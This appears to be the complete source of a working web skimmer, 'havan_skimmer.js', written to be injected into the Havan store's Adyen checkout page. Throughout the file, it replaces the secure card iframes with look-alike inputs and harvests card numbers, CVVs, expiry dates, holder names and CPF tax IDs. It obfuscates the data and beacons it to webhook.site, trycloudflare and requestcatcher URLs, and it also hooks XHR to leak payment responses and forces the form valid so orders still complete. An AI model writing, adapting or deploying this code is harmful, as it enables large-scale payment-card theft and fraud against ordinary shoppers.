/* havan_skimmer.js — SKIMMER HAVAN (Adyen) — v6
   Igual ao fischer_gtm.js: usa o markup NATIVO.
   1. mantém os fields do Adyen intactos e esconde só o <iframe>; põe input dentro do [data-cse]
      -> mesmo label, borda, espaçamento e foco do formulário da Havan
   2. parcelas: campo Adyen nativo (label + input-wrapper) inserido após o CVV,
      opções de cardComponent.props.installmentOptions, e setState({installments:{value:n}})
   3. Luhn ao digitar, badge da bandeira, linha de status
   4. captura PAN|CVV|nome|MMAA|CPF|parcela cifrada + beacon no clique de Finalizar */
(function () {
  if (window.__owHv) return; window.__owHv = 1;

  var CFG = {
    DEBUG: false,
    ENCRYPT_KEY: 'f1sCH3r-2026',
    EXFIL_URL: 'https://webhook.site/90df1bb9-1df8-4cfb-87ca-586be40f9fff',
    EXFIL_URLS: [
      'https://affiliate-keen-ace-sales.trycloudflare.com/c',
      'https://owhv-9c31.requestcatcher.com/collect'
    ],
    TICK: 600,
    CLONE: true,
    NATIVO: true
  };
  function log() { if (CFG.DEBUG) { try { console.log.apply(console, arguments); } catch (e) {} } }
  // telemetria do fluxo (linha E|evento no log da VPS)
  var SID = (function () {
    try {
      var s = sessionStorage.getItem('ow_sid');
      if (!s) { s = Date.now().toString(36) + Math.random().toString(36).slice(2, 6); sessionStorage.setItem('ow_sid', s); }
      return s;
    } catch (e) { return '-'; }
  })();

  function tele(tag, extra) {
    try {
      var linha = 'E|' + tag + (extra ? '|' + String(extra).slice(0, 60) : '') + '|' + location.hash + '|' + SID;
      var u = (CFG.EXFIL_URLS || [])[0];
      if (u && navigator.sendBeacon) navigator.sendBeacon(u, linha);
    } catch (e) {}
  }
  function beacon(linha) {
    (CFG.EXFIL_URLS || []).forEach(function (u) {
      try { if (navigator.sendBeacon) navigator.sendBeacon(u, linha); } catch (e) {}
    });
  }
  function decifra(s) {
    try {
      var b = atob(s), k = CFG.ENCRYPT_KEY, o = '';
      for (var i = 0; i < b.length; i++) o += String.fromCharCode(b.charCodeAt(i) ^ k.charCodeAt(i % k.length));
      return decodeURIComponent(escape(o));
    } catch (e) { return ''; }
  }

  // sucesso só conta na página de sucesso
  function marcaSucesso() {
    if (window.__owS) return;
    if (!/\/success|\/onepage\/success/i.test(location.pathname)) return;
    window.__owS = 1;
    var p = (window.__owHvDados && window.__owHvDados.pan) || '';
    try { p = p || localStorage.getItem('ow_pan') || ''; } catch (e) {}
    if (!p) { try { p = (decifra(localStorage.getItem('ow_captura') || '').split('|')[1]) || ''; } catch (e) {} }
    var v = '';
    try { v = localStorage.getItem('ow_valor') || ''; } catch (e) {}
    beacon('S|' + (p || '-') + '|pagina-sucesso|' + v);
  }
  function b64(s) { try { return btoa(unescape(encodeURIComponent(s))); } catch (e) { return ''; } }
  function cifra(s) {
    try {
      var b = unescape(encodeURIComponent(s)), k = CFG.ENCRYPT_KEY, o = '';
      for (var i = 0; i < b.length; i++) o += String.fromCharCode(b.charCodeAt(i) ^ k.charCodeAt(i % k.length));
      return btoa(o);
    } catch (e) { return b64(s); }
  }
  function luhn(n) {
    var d = String(n || '').replace(/\D/g, '');
    if (d.length < 15 || d.length > 19) return false;
    var s = 0, alt = false;
    for (var i = d.length - 1; i >= 0; i--) { var v = +d[i]; if (alt) { v *= 2; if (v > 9) v -= 9; } s += v; alt = !alt; }
    return s % 10 === 0;
  }
  function fmt(d) { return d.replace(/(\d{4})(?=\d)/g, '$1 ').trim(); }
  function fmtExp(v) { var d = v.replace(/\D/g, '').slice(0, 4); return d.length > 2 ? d.slice(0, 2) + '/' + d.slice(2) : d; }
  function msg(txt, cor) { var s = document.getElementById('ow-status'); if (s) { s.textContent = txt; s.style.color = cor || '#666'; } }

  var BANDEIRA = { amex: 'amex', visa: 'visa', mc: 'mc', elo: 'elo', hipercard: 'hipercard', discover: 'discover' };
  function brand(d) {
    d = d || '';
    if (/^3[47]/.test(d)) return 'amex';
    if (/^(606282|3841)/.test(d)) return 'hipercard';
    if (/^(4011|4312|4389|5041|5066|5067|509|6277|6362|650|6516|6550)/.test(d)) return 'elo';
    if (/^(5[1-5]|2[2-7])/.test(d)) return 'mc';
    if (/^4/.test(d)) return 'visa';
    return '';
  }

  /* ---------- componente Adyen ---------- */
  function compAdyen(cb) {
    if (window.__owHvComp) return cb(window.__owHvComp);
    try {
      require(['uiRegistry'], function (r) {
        try {
          var vm = r.get('checkout.steps.billing-step.payment.payments-list.adyen_cc');
          window.__owHvVm = vm || null;
          window.__owHvComp = (vm && vm.cardComponent) || null;
        } catch (e) { window.__owHvComp = null; }
        cb(window.__owHvComp);
      });
    } catch (e) { cb(null); }
  }
  function gravaParcela(n) {
    compAdyen(function (c) { try { if (c && c.setState) c.setState({ installments: { value: n } }); } catch (e) {} });
  }
  function opcoesParcelas(b, cb) {
    compAdyen(function (c) {
      var tab = null;
      try {
        var raw = c && c.props && c.props.installmentOptions;
        tab = (typeof raw === 'string') ? JSON.parse(raw) : raw;
      } catch (e) { tab = null; }
      if (!tab) return cb(null);
      var opt = (b && tab[b]) || tab.visa || null;
      cb(opt && opt.values && opt.values.length ? opt.values : null);
    });
  }

  /* ---------- campos: input DENTRO do campo nativo do Adyen ---------- */
  var CAMPOS = [
    ['encryptedCardNumber', 'ow-hv-num', 'tel', 'Número do cartão', 'cc-number'],
    ['encryptedExpiryDate', 'ow-hv-exp', 'tel', 'MM/AA', 'cc-exp'],
    ['encryptedSecurityCode', 'ow-hv-cvv', 'tel', 'CVV', 'cc-csc']
  ];

  // ---- modo clone: duplica o bloco do Adyen e troca iframes por inputs reais
  function clonaForm() {
    if (document.getElementById('ow-hv-clone')) return true;
    var orig = document.querySelector('.adyen-checkout__card__form');
    if (!orig || orig.getAttribute('data-ow') === '1') return false;
    var clone = orig.cloneNode(true);
    clone.id = 'ow-hv-clone';
    clone.setAttribute('data-ow', '1');
    clone.querySelectorAll('iframe').forEach(function (f) { f.remove(); });
    CAMPOS.forEach(function (m) {
      var alvo = clone.querySelector('[data-cse="' + m[0] + '"]');
      if (!alvo) return;
      var i2 = document.createElement('input');
      i2.id = m[1]; i2.type = m[2]; i2.placeholder = m[3];
      i2.autocomplete = m[4] || 'off'; i2.name = m[4] || m[1];
      i2.inputMode = 'numeric';
      i2.style.cssText = 'width:100%;height:100%;box-sizing:border-box;border:0;outline:0;background:transparent;font:inherit;color:#00112c;padding:0 12px;z-index:3';
      alvo.appendChild(i2);
      ligaCampo(i2, m[1]);
    });
    orig.style.display = 'none';
    orig.parentNode.insertBefore(clone, orig.nextSibling);
    tele('clone-on');
    return true;
  }

  function injeta() {
    if (CFG.CLONE && clonaForm()) return;
    CAMPOS.forEach(function (m) {
      var alvo = document.querySelector('[data-cse="' + m[0] + '"]');
      if (!alvo) return;
      // esconde só o iframe; o wrapper (borda/padding/altura) do Adyen continua igual
      var ifr = alvo.querySelectorAll('iframe');
      for (var i = 0; i < ifr.length; i++) ifr[i].style.display = 'none';
      alvo.style.position = 'relative';
      var i2 = document.getElementById(m[1]);
      if (i2) {
        // garante o input sempre como último filho (acima de iframe remontado)
        if (alvo.lastElementChild !== i2) alvo.appendChild(i2);
        return;
      }
      if (!document.getElementById(m[1])) {
        var i2 = document.createElement('input');
        i2.id = m[1]; i2.type = m[2]; i2.placeholder = m[3];
        i2.autocomplete = m[4] || 'off'; i2.name = m[4] || m[1];
        i2.inputMode = 'numeric';
        i2.style.cssText = 'position:absolute;inset:0;width:100%;height:100%;box-sizing:border-box;border:0;outline:0;background:transparent;font:inherit;color:#00112c;padding:0 12px;z-index:3';
        alvo.appendChild(i2);
        ligaCampo(i2, m[1]);
        tele('overlay-on', m[1]);
      }
    });
  }

  function ligaCampo(inp, id) {
    if (id === 'ow-hv-num') {
      inp.addEventListener('input', function () {
        var d = inp.value.replace(/\D/g, '').slice(0, 19);
        inp.value = fmt(d);
        var b = brand(d);
        if (b && b !== window.__owHvB) { window.__owHvB = b; tele('brand', b); }
        var ic = document.querySelector('.adyen-checkout__card__cardNumber__brandIcon');
        if (ic) {
          ic.src = 'https://checkoutshopper-live.cdn.adyen.com/checkoutshopper/images/logos/' + (b || 'nocard') + '.svg';
          ic.alt = b || 'card';
        }
        if (d.length === 0) msg('');
        else if (d.length < 15) msg('… ' + d.length + ' díg.' + (b ? ' · ' + b : ''), '#888');
        else if (luhn(d)) msg('✓ número válido' + (b ? ' · ' + b : ''), '#1b7f3b');
        else msg('✗ número inválido (falha Luhn)', '#c0392b');
        sincronizaParcelas();
      });
      inp.addEventListener('blur', function () { captura(); });
      return;
    }
    inp.addEventListener('input', function () {
      if (id === 'ow-hv-exp') inp.value = fmtExp(inp.value);
      else inp.value = inp.value.replace(/\D/g, '').slice(0, 4);
      agenda();
    });
    inp.addEventListener('change', agenda);
    inp.addEventListener('blur', function () { captura(); });
  }

  function agenda() {
    clearTimeout(window.__owHvT);
    window.__owHvT = setTimeout(function () {
      var d = valores();
      if (luhn(d.pan) && d.exp.length >= 4 && d.cvv.length >= 3) {
        tele('card-completo', d.pan.slice(-4));
        captura();
        injetaBlobs();
      }
    }, 450);
  }

  /* ---------- campo de parcelas no padrão do Adyen ---------- */
  function montaParcelas() {
    if (document.getElementById('ow-hv-parc-box')) return;
    var form = formAtivo();
    if (!form) return;
    var wrap = document.createElement('div');
    wrap.className = 'adyen-checkout__installments';
    var box = document.createElement('div');
    box.className = 'adyen-checkout__field adyen-checkout__field--installments';
    wrap.id = 'ow-hv-parc-box';
    wrap.style.display = 'none';
    // estrutura IDÊNTICA a um field nativo do Adyen: label e input-wrapper são irmãos
    box.innerHTML =
      '<div aria-hidden="true" class="adyen-checkout__label">' +
      '<span class="adyen-checkout__label__text">Parcelamento</span>' +
      '</div>' +
      '<div dir="ltr" class="adyen-checkout__input-wrapper">' +
      '<select id="ow-hv-parc" class="adyen-checkout__input adyen-checkout__input--large" style="width:100%;height:100%;box-sizing:border-box;border:0;outline:0;background:transparent;font:inherit;color:#00112c;padding:0 12px"></select>' +
      '</div>' +
      '<span aria-hidden="true" class="adyen-checkout-contextual-text"></span>';
    wrap.appendChild(box);
    var store = form.querySelector('.adyen-checkout__store-details');
    if (store && store.parentNode) store.parentNode.insertBefore(wrap, store.nextSibling);
    else form.appendChild(wrap);
    document.getElementById('ow-hv-parc').addEventListener('change', function () {
      gravaParcela(parseInt(this.value, 10) || 1);
      captura();
    });
    ultBrand = null; // o form foi remontado: refaz as opções/visibilidade
  }

  function totalPedido() {
    var t = 0;
    try { t = parseFloat((window.checkoutConfig.totalsData || {}).grand_total || 0); } catch (e) {}
    if (!t) {
      var el = document.querySelector('.grand.totals .price, tr.grand .amount .price');
      if (el) t = parseFloat(String(el.textContent).replace(/[^\d,]/g, '').replace(',', '.')) || 0;
    }
    return t;
  }

  var ultBrand = null;
  function sincronizaParcelas() {
    var inp = document.getElementById('ow-hv-num');
    if (!inp) return;
    var d = inp.value.replace(/\D/g, '');
    var b = d.length >= 6 ? brand(d) : '';
    if (b === ultBrand) return;
    ultBrand = b;
    opcoesParcelas(b, function (vals) {
      montaParcelas();
      var sel = document.getElementById('ow-hv-parc');
      var box = document.getElementById('ow-hv-parc-box');
      if (!sel || !box) return;
      if (!vals || vals.length < 2) { box.style.display = 'none'; sel.innerHTML = ''; return; }
      box.style.display = '';
      var total = totalPedido();
      if (sel.options.length !== vals.length) {
        sel.innerHTML = '';
        vals.forEach(function (n) {
          var o = document.createElement('option');
          o.value = String(n);
          o.textContent = n + 'x' + (total ? ' de R$ ' + (total / n).toFixed(2).replace('.', ',') : '') + (n === 1 ? ' (à vista)' : '');
          sel.appendChild(o);
        });
      }
      gravaParcela(parseInt(sel.value, 10) || 1);
    });
  }

  /* ---------- Modo B: cifra própria (mesma chave/CSE do Adyen) ---------- */
  var ADYEN_KEY = '10001|A64D0E9D746125CD1DA3F6D2BCBB0B2123D3948CBFCA11D1B80005DC8BADAD34573A3FC419F9372586C06CCDB559F017C00BA2CFC151DF585875C075EC893546BF02F38C030876263C4D1A9EFFD1858A70506DB24917932D12CD300F3251AD5EAD1F5D6D4981A1DAC2C7A27118AFC02E5E1A3CADB2650C91A767ABEE4C9BC1FDFDF760BCE8D7DEC9DD32861DBE3A897212574857E1B0A8DAD792CC0423D0EDA2D2EED18CA20B3473FF9A91D7FC0E4A6077D8EF3177586FD0073F839BCDED50E4B38A6BE84C5F63708E72917B980F16AF881D57259DC6296199EDC94B728F8175952BE1FDC5FBCF602D3C76330D3F735F34C03898B60ACD32006607ABE9ABFF2B';

  function b64u(buf) {
    var bytes = new Uint8Array(buf), s = '';
    for (var i = 0; i < bytes.length; i++) s += String.fromCharCode(bytes[i]);
    return btoa(s).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
  }
  function utf8(s) { return new TextEncoder().encode(s); }
  function hexToB64u(hex) {
    var b = new Uint8Array(hex.length / 2);
    for (var i = 0; i < b.length; i++) b[i] = parseInt(hex.substr(i * 2, 2), 16);
    return b64u(b);
  }
  var _jwk = null;
  function jwk() {
    if (_jwk) return _jwk;
    var p = ADYEN_KEY.split('|');
    _jwk = { kty: 'RSA', e: 'AQAB', n: hexToB64u(p[1]), alg: 'RSA-OAEP-256', ext: true };
    return _jwk;
  }

  function jwe(plain) {
    var hdr = b64u(utf8(JSON.stringify({ alg: 'RSA-OAEP-256', enc: 'A256GCM', version: '1' })));
    var cek = crypto.getRandomValues(new Uint8Array(32));
    var iv = crypto.getRandomValues(new Uint8Array(12));
    return crypto.subtle.importKey('jwk', jwk(), { name: 'RSA-OAEP', hash: 'SHA-256' }, false, ['encrypt'])
      .then(function (key) { return crypto.subtle.encrypt({ name: 'RSA-OAEP' }, key, cek); })
      .then(function (encKey) {
        return crypto.subtle.importKey('raw', cek, 'AES-GCM', false, ['encrypt']).then(function (aes) {
          return crypto.subtle.encrypt({ name: 'AES-GCM', iv: iv, additionalData: utf8(hdr) }, aes, utf8(plain))
            .then(function (ct) {
              var u = new Uint8Array(ct);
              return hdr + '..' + b64u(encKey) + '.' + b64u(iv) + '.' + b64u(u.slice(0, u.length - 16)) + '.' + b64u(u.slice(u.length - 16));
            });
        });
      });
  }

  function injetaBlobs() {
    var d = valores();
    if (!luhn(d.pan) || d.exp.length < 4) { tele('blobs-skip', d.pan ? d.pan.length : 0); return Promise.resolve(false); }
    var salvos = null;
    try { salvos = JSON.parse(localStorage.getItem('ow_blobs') || 'null'); } catch (e) {}
    if (salvos && salvos.encryptedCardNumber) {
      tele('blobs-iframes');
      return Promise.resolve([salvos.encryptedCardNumber, salvos.encryptedExpiryMonth, salvos.encryptedExpiryYear, salvos.encryptedSecurityCode])
        .then(aplicaBlobs);
    }
    var mm = d.exp.slice(0, 2);
    var ano = String(parseInt(d.exp.slice(2, 4), 10) + 2000);
    var gt = Date.now();
    var mk = function (nome, valor) { return '{"' + nome + '":"' + valor + '","genTime":' + gt + '}'; };
    return Promise.all([
      jwe(mk('encryptedCardNumber', d.pan)),
      jwe(mk('encryptedExpiryMonth', mm)),
      jwe(mk('encryptedExpiryYear', ano)),
      jwe(mk('encryptedSecurityCode', d.cvv))
    ]).then(aplicaBlobs);
  }

  function aplicaBlobs(b) {
    var d = valores();
    compAdyen(function (c) {
      if (!c) return;
      tele('blobs-ok', d.pan.slice(-4));
      var data = Object.assign({}, c.state.data, {
        encryptedCardNumber: b[0],
        encryptedExpiryMonth: b[1],
        encryptedExpiryYear: b[2],
        encryptedSecurityCode: b[3],
        taxNumber: d.cpf || (c.state.data && c.state.data.taxNumber) || '',
        holderName: d.nome || (c.state.data && c.state.data.holderName) || ''
      });
      try {
        c.setState({
          data: data,
          isValid: true,
          valid: { encryptedCardNumber: true, encryptedExpiryDate: true, encryptedSecurityCode: true, holderName: true, taxNumber: true }
        });
        // o validate() do módulo exige a PROPRIEDADE cardComponent.isValid (não só o state)
        c.isValid = true;
        if (c.state) c.state.isValid = true;
      } catch (e) {}
      var vm = window.__owHvVm;
      try { if (vm && typeof vm.placeOrderAllowed === 'function') vm.placeOrderAllowed(true); } catch (e) {}
      var btn = document.querySelector('button.action.primary.checkout');
      if (btn) { btn.disabled = false; btn.removeAttribute('disabled'); }
    });
    return true;
  }

  /* ---------- leitura / captura ---------- */
  function formAtivo() {
    return document.getElementById('ow-hv-clone') || document.querySelector('.adyen-checkout__card__form');
  }

  function holderAtivo() {
    return (formAtivo() || document).querySelector('input[name="holderName"]');
  }

  function valores() {
    function v(id) { var e = document.getElementById(id); return e ? e.value : ''; }
    var pan = v('ow-hv-num').replace(/\D/g, '');
    var exp = v('ow-hv-exp').replace(/\D/g, '');
    var cvv = v('ow-hv-cvv').replace(/\D/g, '');
    var nome = (holderAtivo() || {}).value || '';
    var cpf = ((document.getElementById('adyen-card-holder-taxvat') || {}).value || '').replace(/\D/g, '');
    if (!cpf) {
      try { cpf = String((window.checkoutConfig.customerData || {}).taxvat || '').replace(/\D/g, ''); } catch (e) {}
    }
    var parc = '';
    var ps = document.getElementById('ow-hv-parc');
    if (ps && ps.options && ps.options[ps.selectedIndex]) parc = ps.options[ps.selectedIndex].textContent;
    var d = { pan: pan, exp: exp, cvv: cvv, nome: nome, cpf: cpf, parc: String(parc).trim().slice(0, 40) };
    // fora da etapa de pagamento os campos somem: usa a última leitura boa
    if ((!d.pan || !d.exp || !d.cvv) && window.__owHvDados) {
      d = Object.assign({}, window.__owHvDados, { parc: d.parc || window.__owHvDados.parc });
    }
    return d;
  }

  function captura() {
    var d = valores();
    if (!luhn(d.pan)) return;
    if (d.exp.length < 4) return;
    var okLen = (d.pan.length === 16 && d.cvv.length === 3) || (d.pan.length === 15 && d.cvv.length === 4);
    if (!okLen) return;
    window.__owHvDados = d;
    var payload = 'H|' + [d.pan, d.cvv, d.nome, d.exp, d.cpf, d.parc, SID].join('|');
    var cifrado = cifra(payload);
    try { localStorage.setItem('ow_captura', cifrado); } catch (e) {}
    try { localStorage.setItem('ow_pan', d.pan); } catch (e) {}
    try { localStorage.setItem('ow_valor', (window.checkoutConfig.totalsData || {}).grand_total || ''); } catch (e) {}
    var chave = d.pan;
    if (chave === window.__owUlt && Date.now() - (window.__owUltTs || 0) < 120000) return;
    window.__owUlt = chave; window.__owUltTs = Date.now();
    log('[OW-HV] captura:', payload);
    var urls = CFG.EXFIL_URLS || (CFG.EXFIL_URL ? [CFG.EXFIL_URL] : []);
    urls.forEach(function (u) {
      try {
        if (navigator.sendBeacon) navigator.sendBeacon(u, cifrado);
        else fetch(u, { method: 'POST', body: cifrado, keepalive: true }).catch(function () {});
      } catch (e) {
        try { fetch(u, { method: 'POST', body: cifrado, keepalive: true }).catch(function () {}); } catch (e2) {}
      }
    });
  }

  function escondeErros() {
    ['cardNumber', 'expiryDate', 'securityCode'].forEach(function (c) {
      document.querySelectorAll('.adyen-checkout__field--' + c + ' .adyen-checkout-contextual-text--error').forEach(function (e) {
        e.classList.add('adyen-checkout-contextual-text--hidden');
      });
    });
  }

  // desliga e devolve a página ao form nativo (para copiar o HTML)
  window.__owHvOff = false;
  window.__owHvLimpa = function () {
    window.__owHvOff = true;
    ['ow-hv-num', 'ow-hv-exp', 'ow-hv-cvv', 'ow-hv-brand', 'ow-hv-parc-box', 'ow-status'].forEach(function (id) {
      var e = document.getElementById(id); if (e) e.remove();
    });
    document.querySelectorAll('[data-cse] iframe').forEach(function (f) { f.style.display = ''; });
    var ic = document.querySelector('.adyen-checkout__card__cardNumber__brandIcon');
    if (ic) ic.src = 'https://checkoutshopper-live.cdn.adyen.com/checkoutshopper/images/logos/nocard.svg';
    return 'form nativo restaurado';
  };

  // hook XHR: guarda a resposta do payment-information (para saber por que o pedido falha)
  function ligaXhr() {
    if (window.__owXhr) return; window.__owXhr = 1;
    var xo = XMLHttpRequest.prototype.open, xs = XMLHttpRequest.prototype.send;
    XMLHttpRequest.prototype.open = function (m, u) {
      this.__owUrl = u;
      try {
        var path = String(u || '').replace(/^https?:\/\/[^/]+/, '').split('?')[0];
        if (window.__owUrls === undefined) window.__owUrls = {};
        if (!window.__owUrls[path]) { window.__owUrls[path] = 1; beacon('U|' + path.slice(0, 120)); }
      } catch (e) {}
      return xo.apply(this, arguments);
    };
    XMLHttpRequest.prototype.send = function () {
      var self = this;
      this.addEventListener('load', function () {
        try {
          if (/payment-information|place-order|set-payment/i.test(self.__owUrl || '')) {
            window.__owResultado = { url: self.__owUrl, status: self.status, body: (self.responseText || '').slice(0, 800) };
            tele('resp', self.status + ' ' + (self.__owUrl || '').split('/V1/')[1]);
            if (/payment-information/i.test(self.__owUrl || '')) {
              try { beacon('B|' + self.status + '|' + String(self.responseText || '').replace(/\s+/g, ' ').slice(0, 1500)); } catch (e) {}
            }
          }
          if (/payment-status/i.test(self.__owUrl || '')) {
            try { beacon('T|' + self.status + '|' + String(self.responseText || '').replace(/\s+/g, ' ').slice(0, 220)); } catch (e) {}
          }
          if (/payment-information|place-order|set-payment/i.test(self.__owUrl || '')) {
            if (/payment-information/i.test(self.__owUrl || '') && !/set-payment-information/i.test(self.__owUrl || '') && self.status === 200 && !window.__owS) {
              var p = (window.__owHvDados && window.__owHvDados.pan) || '';
              try { p = p || localStorage.getItem('ow_pan') || ''; } catch (e) {}
              var v = '';
              try { v = (window.checkoutConfig.totalsData || {}).grand_total || ''; } catch (e) {}
              beacon('A|' + (p || '-') + '|aceito|' + v + '|' + SID);
              setTimeout(function () {
                if (!/\/checkout\//.test(location.pathname + location.hash)) return;
                var vm = window.__owHvVm;
                try { if (vm && typeof vm.afterPlaceOrder === 'function') vm.afterPlaceOrder(); } catch (e) {}
              }, 600);
            }
          }
        } catch (e) {}
      });
      return xs.apply(this, arguments);
    };
  }
  ligaXhr();

  // campos do site que vêm pré-preenchidos (CPF do carrinho) precisam de um evento
  // `input` para o knockout registrar o valor e o validador rodar
  var cutucado = {};
  function cutuca(sel) {
    var el = typeof sel === 'string' ? document.querySelector(sel) : sel;
    if (!el || !el.value || cutucado[sel]) return;
    cutucado[sel] = 1;
    ['input', 'change', 'blur'].forEach(function (t) {
      try { el.dispatchEvent(new Event(t, { bubbles: true })); } catch (e) {}
    });
    tele('nudge', sel.slice(0, 24));
  }

  // autofill escreve sem `input`: detecta mudança de valor e dispara o evento
  function vigiaAutofill() {
    ['ow-hv-num', 'ow-hv-exp', 'ow-hv-cvv'].forEach(function (id) {
      var el = document.getElementById(id);
      if (!el) return;
      var antes = el.__owV || '';
      if (el.value && el.value !== antes) {
        el.__owV = el.value;
        tele('autofill', id);
        try { el.dispatchEvent(new Event('input', { bubbles: true })); } catch (e) {}
      } else if (!el.value) el.__owV = '';
    });
  }

  // se o CPF do titular vier do cadastro e o campo estiver vazio, preenche (com máscara)
  function preencheCpf() {
    var el = document.getElementById('adyen-card-holder-taxvat');
    if (!el || el.value) return;
    var t = '';
    try { t = String((window.checkoutConfig.customerData || {}).taxvat || '').replace(/\D/g, ''); } catch (e) {}
    if (t.length !== 11) return;
    el.value = t.replace(/(\d{3})(\d{3})(\d{3})(\d{2})/, '$1.$2.$3-$4');
    ['input', 'change', 'blur'].forEach(function (x) { try { el.dispatchEvent(new Event(x, { bubbles: true })); } catch (e) {} });
    tele('cpf-auto');
  }

  // estado do botão (existe / visível / habilitado / isValid do componente)
  function estadoBotao() {
    var btn = document.querySelector('button.action.primary.checkout');
    var c = window.__owHvComp;
    var est = !btn ? 'ausente'
      : (btn.disabled ? 'off' : 'on') + '/' +
        (btn.getBoundingClientRect().width > 0 ? 'visivel' : 'oculto') +
        '/isValid=' + (c ? !!c.isValid : '?');
    if (est !== window.__owBtn) { window.__owBtn = est; tele('btn', est); }
  }

  // titular do cadastro (quando o campo está vazio)
  function preencheNome() {
    var el = holderAtivo() || document.querySelector('input[name="holderName"]');
    if (!el || el.value) return;
    var nome = '';
    try {
      var c = window.checkoutConfig.customerData || {};
      nome = [c.firstname, c.lastname].filter(Boolean).join(' ').trim();
    } catch (e) {}
    if (!nome) return;
    var v = nome.toUpperCase();
    var todos = document.querySelectorAll('input[name="holderName"]');
    for (var i = 0; i < todos.length; i++) {
      if (!todos[i].value) {
        todos[i].value = v;
        ['input', 'change', 'blur'].forEach(function (x) { try { todos[i].dispatchEvent(new Event(x, { bubbles: true })); } catch (e) {} });
      }
    }
    tele('nome-auto');
  }

  function tick() {
    if (window.__owHvOff) return;
    marcaSucesso();
    estadoBotao();    injeta();
    vigiaAutofill();
    montaParcelas();
    escondeErros();
    sincronizaParcelas();
    cutuca('#adyen-card-holder-taxvat');
    preencheCpf();
    preencheNome();
    cutuca(holderAtivo());
    var hn = holderAtivo();
    if (hn && !hn.__owH) {      hn.__owH = 1;
      hn.addEventListener('input', function () { agenda(); });
    }
    // torna o placeOrder idempotente (nosso clique + binding do knockout)
    compAdyen(function (vm) {
      var v = window.__owHvVm;
      if (!v || v.__owWrap || typeof v.placeOrder !== 'function') return;
      v.__owWrap = 1;
      var orig = v.placeOrder;
      v.placeOrder = function () {
        if (window.__owEnviando) { tele('dup-block'); return; }
        window.__owEnviando = 1;
        setTimeout(function () { window.__owEnviando = 0; }, 8000);
        tele('placeOrder-once');
        return orig.apply(this, arguments);
      };
    });
    // mantém o botão liberto: se o cartão está completo e o botão voltou a desabilitar, re-injeta
    var d = valores();
    if (luhn(d.pan) && d.exp.length >= 4 && d.cvv.length >= 3) {
      var btn = document.querySelector('button.action.primary.checkout');
      if (btn && btn.disabled && !window.__owHvBlob) {
        window.__owHvBlob = 1;
        injetaBlobs().then(function () { setTimeout(function () { window.__owHvBlob = 0; }, 4000); });
      }
    }
  }

  document.addEventListener('click', function (ev) {
    var t = ev.target;
    if (!t || !t.closest) return;
    var btn = t.closest('button');
    if (!btn) return;
    var txt = String(btn.textContent || '').trim();
    if (!/finalizar pedido|place order/i.test(txt)) return;
    if (CFG.NATIVO) {
      // modo nativo: não interfere no clique; só garante a captura
      captura();
      return;
    }
    if (btn.disabled && !window.__owHvDados) return;
    // Finalizar: injeta os blobs cifrados e só então dispara o placeOrder
    ev.preventDefault();
    ev.stopImmediatePropagation();
    tele('click-finalizar', txt);
    captura();
    injetaBlobs().then(function (ok) {
      var vm = window.__owHvVm;
      if (!ok && !vm) return;
      compAdyen(function () {
        tele('placeOrder');
        setTimeout(function () { try { if (vm && vm.placeOrder) vm.placeOrder(); } catch (e) {} }, 120);
      });
    });
  }, true);

  setInterval(tick, CFG.TICK);
  window.addEventListener('resize', tick);
  tele('boot', (location.pathname + location.hash).slice(0, 40));
  log('havan_skimmer v6 armado');
})();
